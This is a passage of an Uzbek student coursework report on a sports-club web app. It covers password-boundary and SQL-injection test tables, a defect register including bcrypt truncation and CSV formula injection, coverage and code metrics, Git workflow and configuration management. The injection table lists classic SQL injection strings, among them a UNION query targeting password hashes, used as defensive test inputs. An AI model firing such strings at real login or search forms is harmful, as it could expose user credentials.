| ID | Kirish | Sinf / chegara | Kutilgan natija | Haqiqiy natija (tuzatishdan oldin) | Holat (oldin) | Holat (keyin) |
|---|---|---|---|---|---|---|
| P-01 | `abcdef1` — 7 belgi | I1, chegara (min − 1) | 422, xato xabari | Qabul qilindi | O‘tmadi (nuqson) | O‘tdi |
| P-02 | `abcdefg1` — 8 belgi | V1, chegara (min) | Qabul, shu parol bilan kirish | Qabul qilindi | O‘tdi | O‘tdi |
| P-03 | `abcdefgh1` — 9 belgi | V1, chegara (min + 1) | Qabul | Qabul qilindi | O‘tdi | O‘tdi |
| P-04 | 40 belgi | V1, o‘rta qiymat | Qabul | Qabul qilindi | O‘tdi | O‘tdi |
| P-05 | `a`×71 + `1` — 72 bayt | V1, chegara (max) | Qabul | Qabul qilindi | O‘tdi | O‘tdi |
| P-06 | `a`×72 + `1` — 73 bayt | I2, chegara (max + 1) | 422 | Qabul qilindi | O‘tmadi (nuqson) | O‘tdi |
| P-07 | `abcdefgh` | I3 | 422 «raqam bo‘lsin» | Qabul qilindi | O‘tmadi (nuqson) | O‘tdi |
| P-08 | `12345678` | I4 | 422 «harf bo‘lsin» | Qabul qilindi | O‘tmadi (nuqson) | O‘tdi |
| P-09 | `""` | I5 | 422 | 422 | O‘tdi | O‘tdi |
| P-10 | `ж`×35 + `12` — 37 belgi, 72 bayt | V1, chegara (max, kirill) | Qabul | Qabul qilindi | O‘tdi | O‘tdi |
| P-11 | `ж`×36 + `1` — 37 belgi, 73 bayt | I2, chegara (max + 1, kirill) | 422 | Qabul qilindi | O‘tmadi (nuqson) | O‘tdi |
| P-12 | `Sport1` + `x`×74 — 80 belgi | I2 + xavfsizlik | 422; yoki saqlansa, oxiri boshqa parol bilan kirib bo‘lmasligi kerak | Qabul qilindi **va oxiri boshqa parol bilan kirildi** | O‘tmadi (kritik nuqson) | O‘tdi |

**5a-jadval.** In’eksiya hujumlari (qora quti)

| ID | Kirish | Kutilgan | Haqiqiy | Holat |
|---|---|---|---|---|
| S-01 | Login: `admin' OR '1'='1`, parol: `' OR '1'='1` | 401 | 401 | O‘tdi |
| S-02 | Qidiruv: `' OR 'a'='a`, `x%' UNION SELECT password_hash FROM users -- `, `' OR '1'='1` | Ma’lumot sizmaydi | 0 / 0 / 3 natija (pastga qarang) | Test tuzatilgach o‘tdi |
| S-03 | Qidiruv: `%`, `_` | 0 natija (oddiy matn) | 0 | O‘tdi |

S-02 ning birinchi versiyasi `' OR '1'='1` uchun 0 natija kutgan edi, ammo 3 ta mijoz qaytdi. Sabab `sportklub_test` bazasida tekshirildi:

- jami 60 mijoz bor;
- qaytgan uchtasining telefon raqamida «11» ketma-ketligi bor (+998 90 111 22 33, +998 99 932 71 18, +998 93 555 11 22).

Qidiruv kiritilgan satrdagi raqamlarni telefon bo‘yicha ham izlaydi, ya'ni bu **in’eksiya emas, test dizaynidagi xato** (soxta-ijobiy natija). Test qayta yozildi: in’eksiya satri xuddi «11» raqamli qidiruv bilan bir xil natija berishi va barcha mijozlarni qaytarmasligi kerak.

![7-rasm. Qora quti testlari tuzatishdan OLDIN: web 5/7, api 48/55 (7 ta yiqilgan test)](rasmlar/01-test-oldin.png)

![8-rasm. Tuzatishdan KEYIN: barcha P- va S-testlar o‘tdi](rasmlar/02-test-keyin.png)

#### 4.2. Oq quti: `passwordIssue()` va `FailureLimiter`

`passwordIssue()` funksiyasida 4 ta `if` bor, demak siklomatik murakkablik V(G) = 4 + 1 = 5. Mustaqil yo‘llar ham 5 ta (B1…B5, 2.5-banddagi kod izohlariga qarang). Har bir yo‘lga kamida bitta test to‘g‘ri keladi, har bir shart esa ham rost, ham yolg‘on tomonga o‘tkaziladi.

**4b-jadval.** Tarmoqlar va ularni qamragan testlar (`apps/api/test/security.unit.test.ts`)

| Tarmoq | Shart | Rost tomonga test | Yolg‘on tomonga test |
|---|---|---|---|
| B1 | `[...p].length < 8` | `abcdef1` (7), `''`, `abcde1😀` (emoji = 1 belgi) | `abcdefg1` (aynan 8) |
| B2 | `utf8(p).length > 72` | `a`×72+`1` (73 bayt), `ж`×36+`1` (73 bayt, 37 belgi) | `a`×71+`1`, `ж`×35+`12` (aynan 72) |
| B3 | harf (`\p{L}`) yo‘q | `12345678`, `1234!@#$` | `қўғҳ1234` (o‘zbek kirill harfi ham harf) |
| B4 | raqam (`\p{Nd}`) yo‘q | `abcdefgh` | B5 testi |
| B5 | hammasi bajarilgan | `Sport-Klub 2026!` → `null` | — |
| Tartib | Bir nechta qoida buziladi | `123` → birinchi tarmoq (B1) xabari | — |

`FailureLimiter` uchun 6 ta test yozildi:

- limitdan past (bloklanmaydi);
- aynan limitda: kutish = birinchi xato vaqti + oyna − hozir (13 daqiqa);
- kalitlar mustaqil;
- sirpanuvchi oyna: eng eski xato oynadan chiqqach blok ochiladi;
- oyna tugaganda kalit xotiradan o‘chiriladi (xotira cheksiz o‘smaydi);
- standart `Date.now` soati bilan ishlash.

Qamrov `node --experimental-test-coverage` (Python’dagi `coverage.py` ning Node.js’dagi analogi) bilan o‘lchandi.

![9-rasm. Oq quti testlari: 22/22 o‘tdi; rate-limit.ts — 100% (qator, tarmoq, funksiya); password.ts — tarmoq va funksiya 100%](rasmlar/03-oq-quti-qamrov.png)

`password.ts` uchun «qator %» ustunida 73,68% ko‘rinadi, «ochiq qatorlar» esa 1–5. Bu fayl boshidagi **izoh qatorlari**. TypeScript `tsx` orqali JavaScript’ga o‘girilganda izohlar olib tashlanadi, Node’ning source map’ga asoslangan qamrov hisoboti esa ularni «bajarilmagan» deb ko‘rsatadi. Xuddi shu holat `rules.ts` (1–2-qatorlar) va `conflicts.ts` da ham bor. Bajariladigan qatorlar, tarmoqlar va funksiyalar bo‘yicha qamrov 100%.

Butun backend + shared bo‘yicha qamrov (87 ta testning barchasi, `chiqishlar/qamrov-api.txt`):

- qatorlar **94,50%**;
- tarmoqlar **87,11%**;
- funksiyalar **90,91%**.

Eng past tarmoq qamrovi `memberships.ts` da (45%): bu yerda abonementni o‘chirishning xato yo‘llari test qilinmagan. Bu keyingi test to‘plami uchun nomzod.

#### 4.3. Topilgan nuqsonlar

**4c-jadval.** Nuqsonlar reestri (og‘irlik darajasi bilan)

| № | Nuqson | Qanday topildi | Modul | Og‘irlik | Holat |
|---|---|---|---|---|---|
| N-01 | CSV formula in’eksiyasi: eksport faylida `=…` katagi Excel’da bajariladi | Xavfsizlik tahlili (T5) → birlik testi | web: `lib/export` | **Kritik** — mijoz ma’lumotlarini sizdirish yoki buyruq bajarish yo‘li | Tuzatildi, `ee6b115` |
| N-02 | bcrypt 72 baytdan keyingi qismni e’tiborsiz qoldiradi: 80 belgili parol oxiri boshqacha parol bilan ham ochiladi | Qora quti P-12 | shared: `schemas` / api | O‘rta — hujumchi parolning dastlabki 72 baytini bilishi kerak | Tuzatildi, `19272ef` |
| N-03 | Zaif parol siyosati: 6 belgi, harf va raqam talabi yo‘q (`123456`, `abcdefgh` qabul qilinadi) | Qora quti P-01, P-07, P-08 | shared: `schemas` | O‘rta | Tuzatildi, `19272ef` |
| N-04 | Parol almashgandan keyin eski JWT 8 soatgacha ishlaydi | Xavfsizlik tahlili (T3) → integratsion test (RED) | api: `lib/auth` | O‘rta | Tuzatildi, PR #2 |
| N-05 | `react-router` 7.18.4 da ma’lum zaiflik (npm audit: high) | `npm audit` | web: bog‘liqliklar | Past — zaiflik SSR rejimiga tegishli, loyiha SPA | Tuzatildi, `af62c70` |
| N-06 | `package-lock.json` `package.json` bilan mos emas (`tsx` qo‘shilmagan) — `npm ci` yiqiladi | CI’ni sozlash | konfiguratsiya | Past | Tuzatildi, `af62c70` |
| N-07 | S-02 testi soxta-ijobiy natija berdi (raqamli telefon qidiruvini hisobga olmagan) | Yiqilgan testni bazadagi ma’lumot bilan tahlil qilish | test kodi | Past (mahsulot nuqsoni emas) | Test tuzatildi, `a6c87d9` |

#### 4.4. Test hisoboti

**6-jadval.** Test hisoboti (yakuniy ko‘rsatkichlar)

| Ko‘rsatkich | Qiymat | Izoh / tahlil |
|---|---|---|
| Jami test holatlari | **87** avtomatik (web 7 + api 80) | Shundan 4-topshiriqda yangi: qora quti 15 (P, S), oq quti 22, CSV 2, Issue #1 uchun 3 |
| O‘tgan / o‘tmagan testlar | **87 / 0** | Tuzatishdan oldingi birinchi yugurish: web 5/7, api 48/55 (yangi testlarning 9 tasi yiqildi; ulardan 8 tasi mahsulot nuqsoni, 1 tasi test xatosi). Issue #1 testlari tuzatishdan oldin 78/80 |
| Testlardan o‘tish ulushi, % | **100%** (87/87) | Tuzatishdan oldin: (5 + 48) / 62 = 85,5% |
| Topilgan nuqsonlar (kritik / o‘rta / past) | **1 / 3 / 2** mahsulotda + 1 test xatosi | Barchasi yopilgan (4c-jadval) |
| Test qamrovi (coverage), % | Qatorlar 94,5%, tarmoqlar 87,1%; yangi xavfsizlik funksiyalarida tarmoq qamrovi 100% | Tavsiya etilgan ≥ 70% dan yuqori |
| Xulosa: mahsulot relizga tayyormi? | **Ha — v1.1.1** | Chiqish mezonlari bajarildi: kritik/o‘rta nuqson ochiq emas, o‘tish 100% ≥ 95%, qamrov ≥ 70%, prod bog‘liqliklarida high yo‘q, CI yashil. Cheklov: qabul testi (haqiqiy foydalanuvchilar bilan) hali o‘tkazilmagan, uni klubda sinov ishga tushirishda bajarish kerak |

**Tahlil: qaysi modulda nuqson ko‘p va nima uchun.** 7 ta nuqsondan 4 tasi **autentifikatsiya qatlamida** topildi (N-02, N-03, N-04 va sinf sifatida T1).

Sabab: 1–3-topshiriqlarda bu qatlam «ishlaydimi?» savoli bilan test qilingan edi (to‘g‘ri parol → kirish, noto‘g‘ri → 401). «Noto‘g‘ri foydalanilsa nima bo‘ladi?» savoli berilmagan edi. Chegaraviy qiymatlar usuli aynan shu bo‘shliqni ochdi. P-12 bcrypt’ning hujjatlarda kam tilga olinadigan xususiyatini ko‘rsatdi, P-11 esa «belgi» va «bayt» farqini.

Ikkinchi zaif joy — **ma’lumot tizimdan tashqariga chiqadigan nuqta** (CSV eksport, N-01). U yerda kirish ma’lumoti tekshirilgan, chiqish esa yo‘q edi.

Tuzatish bo‘yicha tavsiyalar:

1. Har bir kiritish maydoni uchun ekvivalent sinflar va chegara testlarini yozish.
2. Chiqishlarni (eksport, HTML) kontekstga qarab ekranlash.
3. CI’da `npm audit` ni majburiy qilish (bajarildi).

---

## III. Versiyalar va konfiguratsiyani boshqarish

### 5. Git yordamida versiyalarni boshqarish

#### 5.1. Repozitoriy va commitlar

Repozitoriy: https://github.com/Diyorbek-Faxriddinov/sport-club (ochiq). Commit xabarlari *Conventional Commits* uslubida yozilgan:

- tur va doira — `feat(api)`, `fix(security)`, `test`, `docs`, `ci`, `chore`;
- keyin o‘zbek tilida nima o‘zgargani;
- commit tanasida — nega o‘zgargani.

Har bir commit bitta mantiqiy o‘zgarishni o‘z ichiga oladi. Masalan, parol siyosati, in’eksiya testlari va IP cheklovi uchta alohida commitda; ishchi fayldagi o‘zgarishlar qismlarga bo‘lib indekslangan (`git apply --cached`).

**5a-jadval.** 4-topshiriq commitlari (`git log --no-merges v1.0..HEAD`)

| Commit | Tarmoq | Xabar |
|---|---|---|
| `ee6b115` | feature/4-xavfsizlik | fix(security): CSV eksportida formula in'eksiyasi bartaraf etildi (OWASP A03) |
| `19272ef` | feature/4-xavfsizlik | fix(security): parol siyosati — 8–72 bayt, harf va raqam (bcrypt 72 bayt nuqsoni) |
| `a6c87d9` | feature/4-xavfsizlik | test(security): SQL in'eksiya va LIKE belgilariga qarshi qora quti testlari |
| `f157553` | feature/4-xavfsizlik | feat(security): IP bo'yicha muvaffaqiyatsiz kirishlar cheklovi va oq quti testlari |
| `84932af` | feature/4-xavfsizlik | docs(readme): xavfsizlik bo'limi parol siyosati, IP cheklovi va CSV himoyasi bilan yangilandi |
| `af62c70` | feature/4-xavfsizlik | fix(deps): react-router 7.18.7 ga yangilandi va lock fayl sinxronlandi (OWASP A06) |
| `e4d2447` | feature/4-xavfsizlik | ci: GitHub Actions — typecheck, build, testlar (MySQL 8 servisi) va npm audit |
| `2142ea6` | docs/changelog | docs: CHANGELOG.md va SECURITY.md qo'shildi, README'dan havolalar |
| `be2a48c` | fix/1-sessiyalarni-bekor-qilish | test: Issue #1 — parol almashgach eski token amal qilishini ko'rsatuvchi testlar (RED) |
| `031e922` | fix/1-sessiyalarni-bekor-qilish | fix(auth): parol almashganda eski JWT sessiyalar bekor qilinadi |
| `125468f` | main | chore(git): .mailmap — muallif nomi bir xil ko'rinishi uchun |
| (oxirgi) | main | docs: 4-topshiriq hisoboti — xavfsizlik, testlash va konfiguratsiyani boshqarish |

1–3-topshiriqlardagi commitlar (`30037dd`…`27bb6fe`, jami 11 ta) bilan birga mazmunli commitlar soni 10 tadan ancha ko‘p (5.4-banddagi 11-rasm).

#### 5.2. Tarmoqlar, birlashtirish va konflikt

Tarmoqlar va ularning `main` ga birlashtirilishi:

| Tarmoq | Maqsad | Birlashtirish |
|---|---|---|
| `feature/3-topshiriq` | Patternlar, UI tuzatishlari, sifat | `e6775fe` (`--no-ff`), teg **v1.0** |
| `feature/4-xavfsizlik` | Xavfsizlik tuzatishlari, testlar, CI | `fcdab81` (`--no-ff`) |
| `docs/changelog` | CHANGELOG.md, SECURITY.md | `4089255` — **konflikt hal qilindi**, teg **v1.1.0** |
| `fix/1-sessiyalarni-bekor-qilish` | Issue #1 | PR #2 → `8d0c63f`, teg **v1.1.1** |

**Konflikt.** `docs/changelog` tarmog‘i v1.0 dan ochilgan. Unda README’ning «Xavfsizlik» qatori oxiriga SECURITY.md havolasi qo‘shilgan. Shu vaqtda `feature/4-xavfsizlik` tarmog‘ida xuddi shu qatorning o‘rtasiga yangi himoya choralari yozilgan. Ikkinchi tarmoq `main` ga birlashtirilayotganda Git bitta qatorning ikki xil o‘zgarishini o‘zi birlashtira olmadi:

![10-rasm. Merge konflikti: README.md dagi «Xavfsizlik» qatori ikkala tarmoqda o‘zgargan](rasmlar/04-merge-konflikt.png)

**Hal qilish.** Ikkala o‘zgarish ham kerak edi, shuning uchun qo‘lda birlashtirildi:

- `feature/4-xavfsizlik` versiyasi (`HEAD`) asos qilib olindi;
- oxiriga `docs/changelog` dagi «Zaiflik haqida xabar berish tartibi — SECURITY.md» jumlasi qo‘shildi;
- `<<<<<<<`, `=======`, `>>>>>>>` belgilari olib tashlandi.

So‘ng `git add README.md` va `git commit` bajarildi. Commit xabarida konflikt sababi va qaror yozilgan (`4089255`). Birlashtirishdan keyin barcha testlar qayta ishga tushirildi: 7/7 va 77/77.

#### 5.3. `.gitignore` va teglar

`.gitignore` repozitoriyga quyidagilarni kiritmaydi:

- bog‘liqliklar va yig‘ish natijalari: `node_modules`, `dist`, `*.tsbuildinfo`;
- maxfiy sozlamalar: `.env`, `.env.local`;
- jurnallar va tizim fayllari: `*.log`, `.DS_Store`;
- test qamrovi: `coverage`;
- o‘qituvchining topshiriq fayllari: `docs/*/topshiriq*.docx`.

Push qilishdan oldin butun tarix (`git log -p --all`) `.env` dagi haqiqiy DB paroli va `JWT_SECRET` qiymatlariga skanerlandi. Natija: **0 ta moslik**.

Teglar annotatsiyali (`git tag -a`), semantik versiyalash bo‘yicha:

| Teg | Commit | Mazmuni |
|---|---|---|
| `v1.0` | `e6775fe` | Birinchi reliz: 1–3-topshiriqlar |
| `v1.1.0` | `4089255` | MINOR: xavfsizlik tuzatishlari, testlar, CI, CHANGELOG |
| `v1.1.1` | `8d0c63f` | PATCH: Issue #1 — eski sessiyalar bekor qilinadi |

#### 5.4. `git log --graph`

![11-rasm. git log --graph --oneline --all --decorate: to‘rtta tarmoq, to‘rtta birlashtirish, teglar](rasmlar/05-git-log-graph.png)

#### 5.5. Asosiy Git buyruqlari

7-jadvaldagi buyruqlar ikki joyda bajarildi:

- asosiy repozitoriyda — haqiqiy ish davomida;
- `git revert` va boshqalar — tarixni buzmaslik uchun GitHub’dan olingan vaqtinchalik klonda (12-rasm, `chiqishlar/git-buyruqlar.txt`).

**7-jadval.** Asosiy Git buyruqlari va ularning natijasi

| Buyruq | Vazifasi | Loyihada bajarilgan va natija |
|---|---|---|
| `git init` / `git clone <url>` | Yangi repozitoriy / mavjudidan nusxa | Repozitoriy GitHub’da yaratilgan (Initial commit `79bca33`). `git clone -c core.autocrlf=false …/sport-club.git demo` — to‘liq tarix, 3 ta teg bilan nusxa olindi |
| `git status` | Fayllar holati | Fayl o‘zgargach ` M CHANGELOG.md` (o‘zgargan, indeksda emas), `git add` dan keyin `M  CHANGELOG.md` (indeksda). Konflikt paytida `UU README.md` — ikkala tomonda o‘zgargan |
| `git add <fayl>` | O‘zgarishni indeksga qo‘shish | Har commit uchun faqat tegishli fayllar qo‘shildi; `api.test.ts` ichidagi P- va S-testlari ikki alohida commitga bo‘lindi |
| `git commit -m "xabar"` | Versiyani saqlash | 28 ta commit; masalan, `19272ef fix(security): parol siyosati — …`. Uzun xabarlar `-F fayl` orqali (tana + `Co-Authored-By`) |
| `git log --oneline --graph` | Tarixni ko‘rish | 11-rasm: tarmoqlar, merge commitlar va teglar grafigi |
| `git branch` / `git switch` | Tarmoq yaratish / o‘tish | `git switch -c feature/4-xavfsizlik main`, `git switch -c docs/changelog main`, `git switch -c fix/1-sessiyalarni-bekor-qilish` |
| `git merge <tarmoq>` | Tarmoqlarni birlashtirish | `git merge --no-ff -F msg feature/4-xavfsizlik` — muvaffaqiyatli; `git merge --no-ff docs/changelog` → `CONFLICT (content): Merge conflict in README.md` → qo‘lda hal qilindi |
| `git push` / `git pull` | GitHub’ga yuborish / yangilanish olish | `git push origin main feature/3-topshiriq feature/4-xavfsizlik docs/changelog` → `79bca33..4089255 main -> main`, 3 ta yangi tarmoq. PR GitHub’da birlashtirilgach `git pull` → `8d0c63f` |
| `git tag -a v1.0` | Reliz versiyasini belgilash | `v1.0`, `v1.1.0`, `v1.1.1`; `git push origin v1.0 v1.1.0` → `[new tag]` |
| `git revert <commit>` | Xato commitni bekor qiluvchi yangi commit | Klonda: `017938c` (CHANGELOG’ga sinov qatori) → `git revert --no-edit HEAD` → `32213c8 Revert "…"`, `1 file changed, 1 deletion(-)`. `git diff HEAD~2 --stat` bo‘sh, ya'ni holat to‘liq qaytdi va tarix o‘chirilmadi |

![12-rasm. 7-jadval buyruqlari vaqtinchalik klonda: status, add, commit, revert, branch, tag, pull](rasmlar/19-git-buyruqlar.png)

![13-rasm. GitHub: barcha tarmoqlar (CI holati va PR #2 bilan)](rasmlar/16-github-branches.png)

![14-rasm. GitHub: teglar](rasmlar/17-github-tags.png)

![15-rasm. GitHub: main tarmog‘idagi commitlar tarixi](rasmlar/15-github-commits.png)

### 6. Konfiguratsiyani boshqarish va metrikalar

#### 6.1. Konfiguratsiya elementlari

Konfiguratsiya elementi (KE) — versiyasi kuzatiladigan va o‘zgarishi nazorat qilinadigan har qanday artefakt. Barcha KE’lar Git’da saqlanadi, ammo maxfiy sozlamalar bundan mustasno: ularning faqat namunasi saqlanadi.

**6a-jadval.** Konfiguratsiya elementlari

| Tur | Element | Versiya / identifikator |
|---|---|---|
| Manba kodi | `apps/web` (frontend), `apps/api` (backend), `packages/shared` | Git commit + teg (`v1.1.1`), `package.json` → `0.1.0` (ichki paketlar) |
| Ma’lumotlar bazasi sxemasi | `apps/api/src/db/schema.ts` + migratsiyalar `apps/api/drizzle/0000_init.sql`, `0001_token_version.sql` | Drizzle jurnali `meta/_journal.json` |
| Testlar | `apps/api/test/*.test.ts`, `apps/web/test/*.test.ts` | Kod bilan bir commitda |
| Sozlamalar | `apps/api/.env.example` (namuna), `tsconfig*.json`, `vite.config.ts`, `drizzle.config.ts`, `.gitignore`, `.mailmap` | Git |
| CI | `.github/workflows/ci.yml` | Git |
| Hujjatlar | `README.md`, `CHANGELOG.md`, `SECURITY.md`, `docs/API.md`, `docs/2…4-topshiriq/` | Git, CHANGELOG versiyalari |
| Muhit | Node.js 24.17.0, npm 11.0.0, MySQL 8.0.43, Chrome 158 | 4-jadval, CI’da `node-version: 24`, `mysql:8.0` |
| Bog‘liqliklar (backend) | express 5.3.0, drizzle-orm 0.45.4, mysql2 3.24.6, bcryptjs 3.0.3, jsonwebtoken 9.0.3, helmet 8.3.0, zod 4.6.7; dev: drizzle-kit 0.31.11, tsx 4.23.15, typescript 5.9.3 | `package.json` (diapazon) + `package-lock.json` (aniq versiya) |
| Bog‘liqliklar (frontend) | react 19.3.1, react-dom 19.3.1, react-router 7.18.7, @tanstack/react-query 5.104.5, zustand 5.0.16, recharts 3.10.1, motion 14.6.0, tailwindcss 4.3.3, vite 8.3.5, sonner 2.0.8, lucide-react 1.61.0 | shu kabi |

`package.json` da versiyalar diapazon bilan beriladi (`^7.18.7`). Aniq o‘rnatilgan versiyalar `package-lock.json` da qotiriladi va CI’da `npm ci` aynan shu fayl bo‘yicha o‘rnatadi. Avval lock fayl eskirgan edi (N-06), shuning uchun boshqa kompyuterda boshqa versiyalar o‘rnatilishi mumkin edi.

#### 6.2. SCM jarayoni va o‘zgartirish so‘rovi

SCM bosqichlari loyihaga quyidagicha qo‘llandi:

1. **Identifikatsiya** — KE’lar ro‘yxati (6a-jadval).
2. **Versiyalarni nazorat qilish** — Git, tarmoqlar va teglar.
3. **O‘zgarishlarni boshqarish** — Issue → tahlil → tasdiq → tarmoq → PR → CI → merge.
4. **Holat hisobi** — CHANGELOG.md, teglar, GitHub Releases/Tags.
5. **Audit** — CI tekshiruvi, `git log`, PR tarixi.

**O‘zgartirish so‘rovi (Issue #1 → PR #2):**

1. **Tavsif.** Issue #1 «Parol o‘zgartirilganda eski sessiyalar (JWT) bekor qilinsin» ochildi. Unda turi (xavfsizlik nuqsoni, STRIDE: Spoofing, OWASP A07), qayta hosil qilish qadamlari va kutilgan natija yozilgan.
2. **Tahlil.** Ta’sir 4, ehtimollik 2, risk 8 (o‘rta). Qaysi KE’lar o‘zgarishi aniqlandi: sxema + migratsiya, `lib/auth.ts`, `routes/auth.ts`, `routes/users.ts`, test, CHANGELOG. Orqaga moslik (migratsiya `DEFAULT 0`) va mehnat sarfi (~2 soat) baholandi. Versiya turi: PATCH.
3. **Tasdiq.** Issue’ga izoh yozildi: nuqson test bilan tasdiqlangan, o‘zgarish v1.1.1 ga kiritiladi.
4. **Alohida tarmoqda amalga oshirish.** Tarmoq — `fix/1-sessiyalarni-bekor-qilish`. Avval nuqsonni ko‘rsatuvchi testlar yozildi (`be2a48c`, RED: 2 ta test o‘tmadi, 16-rasm), keyin tuzatish (`031e922`).
5. **Pull Request.** PR #2 ochildi: o‘zgarishlar tavsifi, oldin/keyin jadvali, joylashtirish yo‘riqnomasi (`db:migrate`), `Closes #1`. CI avtomatik ishladi va yashil natija berdi.
6. **Birlashtirish.** PR `main` ga birlashtirildi (`8d0c63f`), Issue #1 avtomatik yopildi, `v1.1.1` tegi qo‘yildi.

![16-rasm. Issue #1 testlari tuzatishdan oldin (RED): eski token hali ham ishlayapti](rasmlar/08-issue1-red.png)

![17-rasm. GitHub Issue #1: tavsif, tahlil, tasdiq izohi; PR #2 orqali yopilgan](rasmlar/13-github-issue.png)

![18-rasm. GitHub Pull Request #2: birlashtirilgan, CI tekshiruvi o‘tgan](rasmlar/14-github-pr.png)

![19-rasm. GitHub Actions: main va PR tarmog‘idagi CI yugurishlari](rasmlar/18-github-actions.png)

**Tuzatishning mohiyati.** `users` jadvaliga `token_version` ustuni qo‘shildi (`DEFAULT 0`):

- token yaratilganda bu qiymat tokenga `tv` maydoni sifatida yoziladi;
- `authenticate` har so‘rovda tokendagi `tv` ni bazadagi qiymat bilan solishtiradi, mos kelmasa 401 qaytaradi;
- parol o‘zgarganda `token_version = token_version + 1` bajariladi, natijada eski tokenlarning barchasi bir vaqtda yaroqsiz bo‘ladi.

Joriy foydalanuvchi tizimdan chiqib ketmasligi uchun `POST /api/auth/password` endi yangi token qaytaradi va frontend uni saqlaydi. Parolsiz tahrirlash, masalan ism o‘zgarishi, seansni uzmaydi. Bu regressiya testi bilan tekshirilgan.

#### 6.3. CHANGELOG.md

`CHANGELOG.md` *Keep a Changelog* formatida yuritiladi. Har bir versiyada `Security`, `Added`, `Changed`, `Fixed` bo‘limlari bor. Fayl oxirida versiyalar orasidagi farqqa havolalar (`compare/v1.0...v1.1.0`) keltirilgan. Hozirgi versiyalar:

- `0.1.0` — prototip;
- `1.0.0` — 1–3-topshiriqlar;
- `1.1.0` — xavfsizlik, testlar, CI;
- `1.1.1` — Issue #1.

Qisqa ko‘chirma:

```
## [1.1.1] — 2026-12-14
### Security
- Parol o'zgartirilganda yoki administrator xodim parolini tiklaganda o'sha foydalanuvchining
  avval berilgan barcha JWT tokenlari bekor qilinadi (#1, STRIDE: Spoofing, OWASP A07).
### Changed
- POST /api/auth/password: 204 No Content o'rniga 200 { token }.
- Bazaga users.token_version ustuni qo'shildi (migratsiya 0001_token_version).
```

#### 6.4. Dasturiy ta’minot metrikalari

`cloc` va `radon` vositalari Python yoki Perl muhitini talab qiladi, `radon` esa faqat Python kodini tahlil qiladi. Shu sababli LOC va siklomatik murakkablik 3-topshiriqda yozilgan `scripts/metrics.mjs` skripti bilan hisoblandi. Skript TypeScript kompilyatorining o‘z AST’idan foydalanadi:

- LOC — izoh va bo‘sh qatorlarsiz;
- V(G) — `if`, `?:`, `case`, sikllar, `&&`, `||`, `??`, `catch` bo‘yicha.

Natija `docs/4-topshiriq/metrikalar/metrics.json` da saqlangan.

**8-jadval.** Dasturiy ta’minot metrikalari

| Metrika | Hisoblash usuli / buyruq | Natija | Tahlil |
|---|---|---|---|
| Commitlar soni | `git rev-list --count HEAD` | **28** (shu hisobot commiti bilan); shundan 4 tasi merge | 4-topshiriqda 15 ta commit (`v1.0..HEAD`): 4 ta `fix`, 1 ta `feat`, 2 ta `test`, 3 ta `docs`, 1 ta `ci`, 1 ta `chore` + 3 ta merge. Commitlarning ko‘pi tuzatish va testlar — bu topshiriqning xavfsizlik va sifatga yo‘naltirilganiga mos |
| Mualliflar bo‘yicha hissa | `git shortlog -sn` | `28  Diyorbek-Faxriddinov` | Yakka loyiha. `.mailmap` qo‘shilgunga qadar bitta muallif ikki xil nom bilan (25 + 1) ko‘rinardi, chunki GitHub veb-interfeysidagi merge profil nomi bilan yozilgan. Commitlarning tanasida AI-yordamchi `Co-Authored-By` sifatida ko‘rsatilgan |
| Kod hajmi (LOC) | `node scripts/metrics.mjs` (izoh va bo‘sh qatorlarsiz) | **12 744** LOC, 116 fayl: frontend 9 139, backend 2 329, shared 1 276 | 3-topshiriqdan beri +101 LOC: yangi xavfsizlik kodi ixcham (`password.ts` 10, `rate-limit.ts` 24 qator). Asosiy hajm frontendda (72%) |
| O‘zgarishlar hajmi (churn) | `git log --no-merges --numstat` (lock fayl va `docs/` siz) | Butun tarix: +14 818 / −183 = **15 001** qator; 4-topshiriq: +583 / −23 = **606** | 4-topshiriq churn’i: testlar 282 qator (47%), hujjatlar va CI 176 (29%), mahsulot kodi atigi 148 (24%). Ya'ni tuzatishlar nuqtali, har bir qator kod o‘zgarishiga ~2 qator test to‘g‘ri keladi. Eng ko‘p o‘zgargan mahsulot fayli — `rate-limit.ts` (38) |
| Siklomatik murakkablik | `node scripts/metrics.mjs` (tavsiya: ≤ 10) | 1 373 funksiya; o‘rtacha **2**, mediana 1, maksimal 38; ≤ 5: 1 292 (94,1%), 6–10: 59, 11–20: 18, > 20: 4; **22 ta funksiya (1,6%) > 10** | Murakkablik me’yorida. 10 dan oshganlarning deyarli hammasi React sahifa komponentlari (shartli JSX) va demo-ma’lumot generatori `createDemoData` (38). Yangi funksiyalar: `passwordIssue` = 5, `FailureLimiter` metodlari ≤ 3 |
| Nuqsonlar zichligi | Nuqsonlar soni / KLOC | 6 / 12,744 = **0,47 nuqson/KLOC** (4-topshiriqda topilgan mahsulot nuqsonlari) | Sanoatda o‘rtacha 1–25/KLOC (relizdan oldin). Past qiymat sifat yaxshiligini emas, faqat **qidirilgan** joylardagi natijani bildiradi: testlar asosan xavfsizlik qatlamiga yo‘naltirilgan edi |
| Testlardan o‘tish ulushi | O‘tgan / jami × 100% | **100%** (87/87); tuzatishdan oldin 85,5% (53/62) | Yiqilgan testlar nuqsonlarni topish uchun yozilgan edi: o‘tish ulushining 85,5% dan 100% ga chiqishi tuzatishlar samarasini ko‘rsatadi |

**Umumiy xulosa.**

- **Faollik.** Loyiha muntazam rivojlangan: 4 ta tarmoq, har biri `main` ga tekshiruvdan keyin qo‘shilgan, 3 ta reliz tegi.
- **Murakkablik.** Kod murakkabligi me’yorida, funksiyalarning 94% ida V(G) ≤ 5. Refaktoring uchun nomzodlar — 22 ta funksiya, ayniqsa `ClientDetailPage` (32) va `AttendancePage` (24) komponentlari.
- **Sifat.** Testlar barchasi o‘tadi, qamrov 94,5%. Topilgan har bir nuqson uchun avval yiqiladigan test yozilgan, shuning uchun ular regressiya sifatida qaytib kela olmaydi.

---

## Nazorat savollari

**1. CIA tamoyillarini misollar bilan tushuntiring.**

CIA — axborot xavfsizligining uchta asosiy xususiyati:

- **Maxfiylik (Confidentiality)** — ma’lumotni faqat ruxsati borlar ko‘radi. «Sport Klub»da: parollar bcrypt xeshi sifatida saqlanadi (XT-01), murabbiy faqat o‘z guruhlarini, mijoz faqat o‘z ma’lumotini ko‘radi (T7).
- **Yaxlitlik (Integrity)** — ma’lumot ruxsatsiz yoki xato tarzda o‘zgartirilmaydi. Misollar: SQL so‘rovlar parametrli (XT-07); bazada `amount > 0`, `end_date ≥ start_date` CHECK cheklovlari bor (XT-04); CSV eksport formulani bajarmaydi (XT-10).
